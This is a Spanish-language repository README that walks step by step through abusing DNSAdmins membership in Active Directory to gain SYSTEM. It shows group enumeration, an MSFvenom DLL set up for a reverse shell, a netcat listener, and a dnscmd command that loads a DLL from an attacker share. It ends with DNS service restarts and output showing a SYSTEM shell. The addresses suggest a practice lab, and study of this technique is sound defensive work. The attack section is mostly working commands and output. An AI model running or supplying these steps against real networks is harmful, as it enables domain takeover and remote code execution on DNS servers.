
## 1. ¿Qué es Living off the Land (LotL)?

Living off the Land es un enfoque utilizado durante la fase de post-explotación que consiste en aprovechar herramientas, binarios y funcionalidades legítimas del propio sistema operativo para ejecutar acciones ofensivas sin depender necesariamente de herramientas externas.

En este repositorio demostraré cómo el abuso de privilegios DNSAdmins en Active Directory puede permitir modificar la configuración del servicio DNS y facilitar la carga de bibliotecas DLL.

## 2. ¿Qué necesita un atacante para lograrlo?

Esta técnica pertenece a la fase de post-explotación. El atacante debe haber obtenido previamente acceso a la infraestructura y disponer de credenciales de un usuario miembro del grupo **DNSAdmins** en Active Directory.

Este privilegio permite administrar determinados aspectos del servicio DNS y, bajo condiciones específicas, puede abrir oportunidades para ejecutar código con los privilegios de la cuenta que ejecuta dicho servicio.

## 3. Enumeración y descubrimiento de privilegios

Una vez obtenido el acceso a la infraestructura, comienza el proceso de enumeración. El objetivo es identificar los grupos a los que pertenece el usuario y determinar el alcance de sus privilegios.

### Enumeración de grupos locales

```cmd
net localgroup
```

Este comando permite visualizar los grupos locales existentes en el equipo.

### Enumeración de grupos del dominio

```cmd
net group /domain
```

Permite identificar los grupos existentes en el dominio.

Para consultar los grupos a los que pertenece el usuario actual:

```cmd
whoami /groups
```

Durante esta etapa identificamos la pertenencia al grupo:

```text
DNSAdmins
```

Este descubrimiento es importante porque los miembros de DNSAdmins poseen capacidades administrativas sobre el servicio DNS.

## 4. Ejecución — DLL Loading mediante DNSAdmins

La lógica de esta técnica consiste en aprovechar los privilegios administrativos sobre el servicio DNS para modificar la propiedad `ServerLevelPluginDll`.

El objetivo es conseguir que el servicio DNS cargue una biblioteca DLL controlada, aprovechando que el servicio se ejecuta bajo el contexto de seguridad de `NT AUTHORITY\SYSTEM`.

### 4.1. Configuración de la DLL

La biblioteca se genera utilizando MSFvenom y se configura para establecer una conexión reversa hacia la máquina atacante.

La conexión debe utilizar un mecanismo de comunicación compatible con el listener seleccionado.

### 4.2. Preparación del listener

En la máquina atacante se prepara el puerto correspondiente para recibir la conexión:

```bash
sudo nc -nlvp 4444
```

### 4.3. Modificación de la configuración DNS

Desde la sesión de administración remota de Windows, se utiliza `dnscmd.exe` para modificar la propiedad correspondiente:

```powershell
dnscmd.exe /config /serverlevelplugindll \\10.10.16.42\share\pwned.dll
```

Resultado:

```text
Registry property serverlevelplugindll successfully reset.
Command completed successfully.
```

### 4.4. Reinicio del servicio DNS

Para aplicar la configuración, se utiliza `sc.exe`, una herramienta nativa de Windows para administrar servicios.

Detener el servicio:

```powershell
sc.exe stop dns
```

Iniciar nuevamente el servicio:

```powershell
sc.exe start dns
```

Con el servicio iniciado, se puede comprobar si la biblioteca fue cargada correctamente.

## 5. Resultado obtenido

En la máquina atacante se observa la conexión entrante:

```text
listening on [any] 4444 ...
connect to [10.10.16.42] from (UNKNOWN) [10.129.96.155] 50633

Microsoft Windows [Version 10.0.14393]
(c) 2016 Microsoft Corporation. All rights reserved.
```

Para verificar el contexto de seguridad de la sesión:

```cmd
whoami
```

Resultado:

```text
nt authority\system
```


```
<3 joseph.  
```

